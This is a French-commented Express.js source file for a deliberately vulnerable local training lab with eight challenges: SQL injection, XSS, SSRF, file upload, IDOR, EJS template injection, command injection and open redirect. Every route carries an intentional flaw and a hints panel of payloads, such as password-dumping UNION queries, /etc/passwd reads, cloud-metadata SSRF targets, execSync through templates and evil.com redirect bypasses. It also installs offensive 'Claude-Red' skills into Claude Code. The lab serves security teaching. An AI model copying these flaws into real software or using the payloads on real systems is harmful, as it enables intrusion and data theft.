// ⚠️  INTENTIONALLY VULNERABLE LAB — LOCAL EDUCATIONAL USE ONLY ⚠️
// Ce serveur contient volontairement des failles de sécurité pour l'entraînement.
// NE JAMAIS déployer en production ou sur un réseau public.

const express = require('express');
const initSqlJs = require('sql.js');
const multer = require('multer');
const { exec } = require('child_process');
const http = require('http');
const https = require('https');
const path = require('path');
const fs = require('fs');
const ejs = require('ejs');

const app = express();
const PORT = 3000;

let db;

// ─── Helpers sql.js ───────────────────────────────────────────────────────────
function query(sql) {
  try {
    const res = db.exec(sql);
    if (!res || res.length === 0) return [];
    const { columns, values } = res[0];
    return values.map(row => Object.fromEntries(columns.map((c, i) => [c, row[i]])));
  } catch (e) {
    throw e;
  }
}

function queryOne(sql, params) {
  const stmt = db.prepare(sql);
  stmt.bind(params);
  const row = stmt.step() ? stmt.getAsObject() : null;
  stmt.free();
  return row;
}

function run(sql, params) {
  db.run(sql, params);
}

// ─── Multer — upload sans validation ──────────────────────────────────────────
const storage = multer.diskStorage({
  destination: (req, file, cb) => {
    const dir = path.join(__dirname, 'uploads');
    if (!fs.existsSync(dir)) fs.mkdirSync(dir);
    cb(null, dir);
  },
  filename: (req, file, cb) => cb(null, file.originalname),
});
const upload = multer({ storage });

app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use('/uploads', express.static(path.join(__dirname, 'uploads')));

// ─── Helpers HTML ──────────────────────────────────────────────────────────────
const layout = (title, skill, body) => `<!DOCTYPE html>
<html lang="fr">
<head>
<meta charset="UTF-8">
<title>${title} — claudeRed Lab</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:monospace;background:#0d0d0d;color:#e0e0e0;padding:20px}
  a{color:#ff4444;text-decoration:none}a:hover{text-decoration:underline}
  h1{color:#ff4444;margin-bottom:4px}
  h2{color:#ff8800;margin:20px 0 8px}
  .badge{display:inline-block;background:#ff4444;color:#000;padding:2px 8px;font-size:11px;border-radius:3px;margin-bottom:12px}
  .skill{background:#1a1a2e;border-left:3px solid #ff8800;padding:8px 12px;margin-bottom:16px;font-size:13px}
  .skill span{color:#ff8800}
  form{background:#111;padding:16px;border:1px solid #333;margin:12px 0}
  input[type=text],input[type=file],textarea{width:100%;padding:8px;background:#1a1a1a;border:1px solid #444;color:#e0e0e0;font-family:monospace;margin:4px 0 8px}
  button{background:#ff4444;color:#000;border:none;padding:8px 20px;cursor:pointer;font-family:monospace;font-weight:bold}
  button:hover{background:#ff6666}
  .result{background:#0a1a0a;border:1px solid #2a4a2a;padding:12px;margin-top:12px;white-space:pre-wrap}
  .warning{background:#1a0a00;border:1px solid #ff4400;padding:10px;margin:10px 0;font-size:13px}
  nav{background:#111;padding:10px;margin-bottom:20px;border:1px solid #333}
  nav a{margin-right:16px;font-size:13px}
  table{width:100%;border-collapse:collapse;margin-top:8px}
  td,th{border:1px solid #333;padding:6px 10px;text-align:left;font-size:13px}
  th{background:#1a1a1a;color:#ff8800}
  .comment{background:#111;border:1px solid #333;padding:8px;margin:6px 0}
  .comment .author{color:#ff8800;font-size:12px}
</style>
</head>
<body>
<nav>
  <a href="/">Home</a>
  <a href="/sqli">SQLi</a>
  <a href="/xss">XSS</a>
  <a href="/ssrf">SSRF</a>
  <a href="/upload">Upload</a>
  <a href="/idor">IDOR</a>
  <a href="/ssti">SSTI</a>
  <a href="/rce">RCE</a>
  <a href="/redirect">Open Redirect</a>
</nav>
<h1>${title}</h1>
<span class="badge">INTENTIONALLY VULNERABLE</span>
${skill ? `<div class="skill"><span>Skill Claude-Red :</span> ${skill}</div>` : ''}
${body}
</body></html>`;

// ─── Page d'accueil ────────────────────────────────────────────────────────────
app.get('/', (req, res) => {
  res.send(layout('claudeRed Lab', null, `
<div class="warning">⚠️ Ce lab est intentionnellement vulnérable. Usage local uniquement pour l'entraînement à la sécurité offensive.</div>
<h2>Challenges disponibles</h2>
<table>
<tr><th>Challenge</th><th>Vulnérabilité</th><th>Skill Claude-Red</th><th>Difficulté</th></tr>
<tr><td><a href="/sqli">SQL Injection</a></td><td>Concaténation SQL directe</td><td>offensive-sqli</td><td>Facile</td></tr>
<tr><td><a href="/xss">XSS (Reflected + Stored)</a></td><td>Injection JS sans encodage</td><td>offensive-xss</td><td>Facile</td></tr>
<tr><td><a href="/ssrf">SSRF</a></td><td>Fetch d'URL sans whitelist</td><td>offensive-ssrf</td><td>Moyen</td></tr>
<tr><td><a href="/upload">File Upload</a></td><td>Upload sans validation</td><td>offensive-file-upload</td><td>Moyen</td></tr>
<tr><td><a href="/idor">IDOR</a></td><td>Accès profil sans auth</td><td>offensive-idor</td><td>Facile</td></tr>
<tr><td><a href="/ssti">SSTI — EJS</a></td><td>Template rendu depuis input user</td><td>offensive-ssti</td><td>Difficile</td></tr>
<tr><td><a href="/rce">RCE / Command Injection</a></td><td>exec() sur input non sanitisé</td><td>offensive-rce</td><td>Difficile</td></tr>
<tr><td><a href="/redirect">Open Redirect</a></td><td>Redirection vers toute URL</td><td>offensive-open-redirect</td><td>Facile</td></tr>
</table>
<h2>Installation des skills Claude-Red</h2>
<div class="result">cp -r /Users/josseaume/Desktop/Claude-Red/Skills ~/.claude/skills/
# Puis dans Claude Code, les skills se déclenchent automatiquement au contexte.</div>
`));
});

// ─── 1. SQL INJECTION ─────────────────────────────────────────────────────────
app.get('/sqli', (req, res) => {
  const search = req.query.search || '';
  let result = '';

  if (search) {
    try {
      // FAILLE : concaténation directe sans paramètre préparé
      const sql = `SELECT id, username, email, role FROM users WHERE username = '${search}'`;
      const rows = query(sql);
      result = `<div class="result">Requête : <span style="color:#ff8800">${sql}</span>\n\nRésultats : ${rows.length} ligne(s)</div>`;
      if (rows.length > 0) {
        result += `<table><tr><th>id</th><th>username</th><th>email</th><th>role</th></tr>`;
        rows.forEach(r => {
          result += `<tr><td>${r.id}</td><td>${r.username}</td><td>${r.email}</td><td>${r.role}</td></tr>`;
        });
        result += '</table>';
      }
    } catch (e) {
      result = `<div class="result" style="color:#ff4444">Erreur SQL : ${e.message}</div>`;
    }
  }

  res.send(layout('SQL Injection', 'offensive-sqli', `
<h2>Recherche d'utilisateur</h2>
<p>Cherche un utilisateur par nom. Requête construite par concaténation.</p>
<form method="GET" action="/sqli">
  <label>Username :</label>
  <input type="text" name="search" value="${search.replace(/"/g, '&quot;')}" placeholder="alice">
  <button type="submit">Rechercher</button>
</form>
${result}
<h2>Hints</h2>
<div class="result">Payloads classiques :
  ' OR '1'='1                                           — bypass, tous les users
  ' OR 1=1 --                                           — commentaire SQL
  ' UNION SELECT 1,username,password,email,role FROM users --   — exfil passwords
  ' UNION SELECT 1,password,email,role,username FROM users WHERE role='admin' --

Note SQLite : pas de SLEEP(), utilise randomblob(1000000) pour time-based.
Objectif : récupérer le mot de passe de l'admin (c'est un flag !).</div>
`));
});

// ─── 2. XSS ───────────────────────────────────────────────────────────────────
app.get('/xss', (req, res) => {
  const comments = query('SELECT * FROM comments ORDER BY id DESC');
  const commentHtml = comments.map(c =>
    `<div class="comment"><div class="author">${c.author}</div><div>${c.content}</div></div>`
  ).join('');

  const name = req.query.name || '';
  // FAILLE : reflet direct sans encodage HTML
  const reflected = name ? `<div class="result">Bonjour, ${name} !</div>` : '';

  res.send(layout('Cross-Site Scripting (XSS)', 'offensive-xss', `
<h2>XSS Reflected — Formulaire de salutation</h2>
<form method="GET" action="/xss">
  <label>Ton nom :</label>
  <input type="text" name="name" value="${name.replace(/"/g, '&quot;')}" placeholder="Alice">
  <button type="submit">Saluer</button>
</form>
${reflected}
<h2>XSS Stored — Tableau de commentaires</h2>
<form method="POST" action="/xss/comment">
  <label>Auteur :</label>
  <input type="text" name="author" placeholder="Pseudo">
  <label>Commentaire :</label>
  <textarea name="content" rows="3" placeholder="Ton message..."></textarea>
  <button type="submit">Poster</button>
</form>
${commentHtml}
<h2>Hints</h2>
<div class="result">Payloads :
  Reflected : ?name=&lt;script&gt;alert(document.cookie)&lt;/script&gt;
  Stored    : poster &lt;img src=x onerror=alert('XSS stored!')&gt; dans les commentaires
  SVG       : &lt;svg/onload=alert(1)&gt;
  Escalade  : vol de cookie, keylogger JS, phishing via iframe</div>
`));
});

app.post('/xss/comment', (req, res) => {
  const { author, content } = req.body;
  // FAILLE : stockage sans sanitisation
  if (author && content) {
    run('INSERT INTO comments (author, content) VALUES (?, ?)', [author, content]);
  }
  res.redirect('/xss');
});

// ─── 3. SSRF ──────────────────────────────────────────────────────────────────
app.get('/ssrf', (req, res) => {
  const url = req.query.url || '';
  if (!url) return res.send(layout('SSRF', 'offensive-ssrf', buildSsrfPage(url, '')));

  const mod = url.startsWith('https') ? https : http;
  const chunks = [];

  try {
    // FAILLE : fetch sans whitelist ni filtre d'adresse
    const request = mod.get(url, (resp) => {
      resp.on('data', chunk => chunks.push(chunk));
      resp.on('end', () => {
        const body = Buffer.concat(chunks).toString().substring(0, 2000);
        const result = `<div class="result">Status: ${resp.statusCode}\n\n${body}</div>`;
        res.send(layout('SSRF', 'offensive-ssrf', buildSsrfPage(url, result)));
      });
    });
    request.on('error', (e) => {
      res.send(layout('SSRF', 'offensive-ssrf', buildSsrfPage(url,
        `<div class="result" style="color:#ff4444">Erreur : ${e.message}</div>`)));
    });
    request.setTimeout(5000, () => {
      request.destroy();
      res.send(layout('SSRF', 'offensive-ssrf', buildSsrfPage(url,
        `<div class="result" style="color:#ff4444">Timeout</div>`)));
    });
  } catch (e) {
    res.send(layout('SSRF', 'offensive-ssrf', buildSsrfPage(url,
      `<div class="result" style="color:#ff4444">Erreur : ${e.message}</div>`)));
  }
});

function buildSsrfPage(url, result) {
  return `
<h2>Fetcher d'URL</h2>
<p>Ce service récupère toute URL sans validation.</p>
<form method="GET" action="/ssrf">
  <label>URL :</label>
  <input type="text" name="url" value="${url.replace(/"/g, '&quot;')}" placeholder="http://127.0.0.1:3000/admin">
  <button type="submit">Fetch</button>
</form>
${result}
<h2>Hints</h2>
<div class="result">Cibles à tester :
  http://127.0.0.1:3000/admin        — endpoint admin local (flag !)
  http://localhost:3000/api/internal — API interne
  http://169.254.169.254/latest/meta-data/  — IMDS AWS (si cloud)

Bypass de filtre (si whitelist était en place) :
  http://127.1/          — forme courte
  http://0x7f000001/     — hex
  http://[::1]/          — IPv6</div>`;
}

// Endpoint admin — accessible seulement depuis localhost (via SSRF)
app.get('/admin', (req, res) => {
  const ip = req.ip || req.socket.remoteAddress || '';
  const isLocal = ip.includes('127.0.0.1') || ip.includes('::1') || ip.includes('::ffff:127');
  if (!isLocal) return res.status(403).send('403 Forbidden — accès interne uniquement');
  const users = query('SELECT * FROM users');
  res.json({ flag: 'Flag{SSRF_internal_access_granted}', users });
});

app.get('/api/internal', (req, res) => {
  const ip = req.ip || req.socket.remoteAddress || '';
  const isLocal = ip.includes('127.0.0.1') || ip.includes('::1') || ip.includes('::ffff:127');
  if (!isLocal) return res.status(403).send('403 Forbidden');
  res.json({ secret: 'Flag{SSRF_internal_api}', db_password: 'prod-db-pass-9x2k' });
});

// ─── 4. FILE UPLOAD ───────────────────────────────────────────────────────────
app.get('/upload', (req, res) => {
  const uploaded = req.query.file || '';
  const result = uploaded
    ? `<div class="result">Fichier uploadé : <a href="/uploads/${uploaded}">/uploads/${uploaded}</a></div>`
    : '';
  res.send(layout('File Upload', 'offensive-file-upload', `
<h2>Upload de fichier</h2>
<p>Aucune validation de type MIME, extension ou contenu.</p>
<form method="POST" action="/upload" enctype="multipart/form-data">
  <label>Fichier :</label>
  <input type="file" name="file">
  <button type="submit">Uploader</button>
</form>
${result}
<h2>Hints</h2>
<div class="result">Techniques à tester :
  1. Créer un fichier HTML avec XSS :
     echo '&lt;script&gt;alert("XSS via upload")&lt;/script&gt;' > xss.html
     → Uploader puis ouvrir /uploads/xss.html

  2. SVG malveillant :
     &lt;svg xmlns="http://www.w3.org/2000/svg"&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/svg&gt;

  3. Path traversal dans le nom de fichier :
     Renommer le fichier en "../../index.js" avant d'uploader
     (écrase le code source !)

  4. Upload d'un fichier .js et tenter de l'exécuter via require()

Note : les fichiers .php ne s'exécutent pas en Node.js.
Objectif : écraser un fichier du serveur ou déclencher XSS.</div>
`));
});

app.post('/upload', upload.single('file'), (req, res) => {
  if (!req.file) return res.redirect('/upload');
  // FAILLE : originalname non sanitisé (path traversal possible)
  res.redirect(`/upload?file=${encodeURIComponent(req.file.filename)}`);
});

// ─── 5. IDOR ──────────────────────────────────────────────────────────────────
app.get('/idor', (req, res) => {
  res.send(layout('IDOR', 'offensive-idor', `
<h2>Profils utilisateurs</h2>
<p>Tu es connecté en tant qu'alice (id=2). Consultation via l'API sans vérification d'autorisation.</p>
<form onsubmit="fetchProfile(event)">
  <label>ID utilisateur :</label>
  <input type="text" id="userId" value="2" placeholder="1, 2, 3, 4...">
  <button type="submit">Voir profil</button>
</form>
<div id="result"></div>
<h2>Hints</h2>
<div class="result">Enumération :
  GET /api/profile?id=1  — profil admin (flag + password !)
  GET /api/profile?id=2  — alice (toi)
  GET /api/profile?id=3  — bob
  GET /api/profile?id=4  — charlie

Objectif : accéder au profil admin et lire son password (c'est un flag).</div>
<script>
async function fetchProfile(e) {
  e.preventDefault();
  const id = document.getElementById('userId').value;
  try {
    const resp = await fetch('/api/profile?id=' + encodeURIComponent(id));
    const data = await resp.json();
    document.getElementById('result').innerHTML =
      '<div class="result">' + JSON.stringify(data, null, 2) + '</div>';
  } catch(err) {
    document.getElementById('result').innerHTML =
      '<div class="result" style="color:#ff4444">Erreur : ' + err.message + '</div>';
  }
}
</script>
`));
});

app.get('/api/profile', (req, res) => {
  const id = req.query.id;
  // FAILLE : aucune vérification que id == session.userId
  const user = queryOne('SELECT * FROM users WHERE id = ?', [id]);
  if (!user) return res.json({ error: 'Utilisateur non trouvé' });
  res.json(user); // expose password !
});

// ─── 6. SSTI — EJS ────────────────────────────────────────────────────────────
app.get('/ssti', (req, res) => {
  const template = req.query.template || 'Bonjour <%= user %> !';
  const user = req.query.user || 'Visiteur';
  let rendered = '';
  let error = '';

  try {
    // FAILLE : input utilisateur rendu directement comme template EJS
    const output = ejs.render(template, { user, require, process });
    rendered = `<div class="result">${output}</div>`;
  } catch (e) {
    error = `<div class="result" style="color:#ff4444">Erreur template : ${e.message}</div>`;
  }

  res.send(layout('SSTI — EJS', 'offensive-ssti', `
<h2>Moteur de template EJS</h2>
<p>L'input utilisateur est rendu directement comme template EJS côté serveur.</p>
<form method="GET" action="/ssti">
  <label>Template :</label>
  <input type="text" name="template" value="${template.replace(/"/g, '&quot;').replace(/</g, '&lt;')}" placeholder="Bonjour &lt;%= user %&gt; !">
  <label>Variable user :</label>
  <input type="text" name="user" value="${user.replace(/"/g, '&quot;')}">
  <button type="submit">Render</button>
</form>
${rendered}${error}
<h2>Hints</h2>
<div class="result">EJS : &lt;%= expr %&gt; = affiche, &lt;% code %&gt; = exécute

Payloads à tester (copie dans le champ template) :
  &lt;%= 7*7 %&gt;                                        — détection (49)
  &lt;%= process.version %&gt;                           — version Node.js
  &lt;%= process.env.PATH %&gt;                          — variables d'env
  &lt;%= require('fs').readdirSync('.').toString() %&gt;   — liste fichiers
  &lt;%= require('fs').readFileSync('package.json','utf8') %&gt;  — lire fichier
  &lt;%= require('child_process').execSync('id').toString() %&gt; — RCE !</div>
`));
});

// ─── 7. RCE / COMMAND INJECTION ───────────────────────────────────────────────
app.get('/rce', (req, res) => {
  const host = req.query.host || '';
  if (!host) return res.send(layout('RCE — Command Injection', 'offensive-rce', buildRcePage(host, '')));

  // FAILLE : concaténation directe dans exec()
  exec(`ping -c 2 ${host}`, { timeout: 8000 }, (err, stdout, stderr) => {
    const output = stdout || stderr || (err && err.message) || 'Pas de sortie';
    const result = `<div class="result">${output}</div>`;
    res.send(layout('RCE — Command Injection', 'offensive-rce', buildRcePage(host, result)));
  });
});

function buildRcePage(host, result) {
  return `
<h2>Outil de ping</h2>
<p>La commande est construite par concaténation sans sanitisation.</p>
<form method="GET" action="/rce">
  <label>Hôte :</label>
  <input type="text" name="host" value="${host.replace(/"/g, '&quot;')}" placeholder="127.0.0.1">
  <button type="submit">Ping</button>
</form>
${result}
<h2>Hints</h2>
<div class="result">Commande exécutée : ping -c 2 &lt;HOST&gt;

Injection basique :
  127.0.0.1; id              — exécute id après ping
  127.0.0.1 && whoami        — si ping réussit
  127.0.0.1 | cat /etc/passwd  — pipe
  127.0.0.1; ls -la          — liste fichiers du lab
  127.0.0.1; cat index.js    — lire le code source
  127.0.0.1; env             — variables d'environnement

Escalade : reverse shell, lecture de fichiers sensibles.</div>`;
}

// ─── 8. OPEN REDIRECT ─────────────────────────────────────────────────────────
app.get('/redirect', (req, res) => {
  const url = req.query.url || '';
  const go = req.query.go === '1';

  if (url && go) {
    // FAILLE : redirection sans validation de domaine
    return res.redirect(url);
  }

  res.send(layout('Open Redirect', 'offensive-open-redirect', `
<h2>Redirection post-connexion</h2>
<p>Paramètre ?url= redirige sans validation du domaine cible.</p>
<form method="GET" action="/redirect">
  <label>URL de destination :</label>
  <input type="text" name="url" value="${url.replace(/"/g, '&quot;')}" placeholder="https://example.com">
  <button type="submit">Tester</button>
</form>
${url ? `<div class="result">Cible : <strong style="color:#ff8800">${url}</strong><br><br>
<a href="/redirect?url=${encodeURIComponent(url)}&amp;go=1">→ Déclencher la redirection</a></div>` : ''}
<h2>Hints</h2>
<div class="result">Cas d'usage offensif :
  1. Phishing : lien légitime (localhost:3000) qui redirige vers clone malveillant
  2. OAuth abuse : si ce param est utilisé comme redirect_uri dans un flow OAuth

Bypass de filtre (si whitelist "doit commencer par /") :
  //evil.com               — protocol-relative URL
  /\\evil.com               — backslash trick
  /%2Fevil.com             — URL encoding du slash
  https:evil.com           — malformé, certains parsers l'acceptent

Objectif : créer un lien pointant vers ce lab qui redirige vers https://example.com</div>
`));
});

// ─── Init DB + démarrage ──────────────────────────────────────────────────────
async function start() {
  const SQL = await initSqlJs();
  db = new SQL.Database();

  db.run(`CREATE TABLE users (
    id INTEGER PRIMARY KEY,
    username TEXT,
    password TEXT,
    email TEXT,
    role TEXT
  )`);
  db.run(`INSERT INTO users VALUES (1,'admin','Flag{SQLi_admin_pwned}','admin@lab.local','admin')`);
  db.run(`INSERT INTO users VALUES (2,'alice','alice2024!','alice@lab.local','user')`);
  db.run(`INSERT INTO users VALUES (3,'bob','b0bpass99','bob@lab.local','user')`);
  db.run(`INSERT INTO users VALUES (4,'charlie','charlie123','charlie@lab.local','user')`);

  db.run(`CREATE TABLE comments (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    author TEXT,
    content TEXT
  )`);
  db.run(`INSERT INTO comments (author, content) VALUES ('admin','Bienvenue sur le lab !')`);
  db.run(`INSERT INTO comments (author, content) VALUES ('alice','Super outil de formation.')`);

  app.listen(PORT, () => {
    console.log(`
╔══════════════════════════════════════════════════════╗
║          claudeRed — Vulnerable Lab                  ║
║     ⚠️  USAGE EDUCATIF LOCAL UNIQUEMENT ⚠️            ║
╠══════════════════════════════════════════════════════╣
║  Lab      →  http://localhost:${PORT}                  ║
║  SQLi     →  http://localhost:${PORT}/sqli              ║
║  XSS      →  http://localhost:${PORT}/xss               ║
║  SSRF     →  http://localhost:${PORT}/ssrf              ║
║  Upload   →  http://localhost:${PORT}/upload            ║
║  IDOR     →  http://localhost:${PORT}/idor              ║
║  SSTI     →  http://localhost:${PORT}/ssti              ║
║  RCE      →  http://localhost:${PORT}/rce               ║
║  Redirect →  http://localhost:${PORT}/redirect          ║
╚══════════════════════════════════════════════════════╝`);
  });
}

start().catch(console.error);
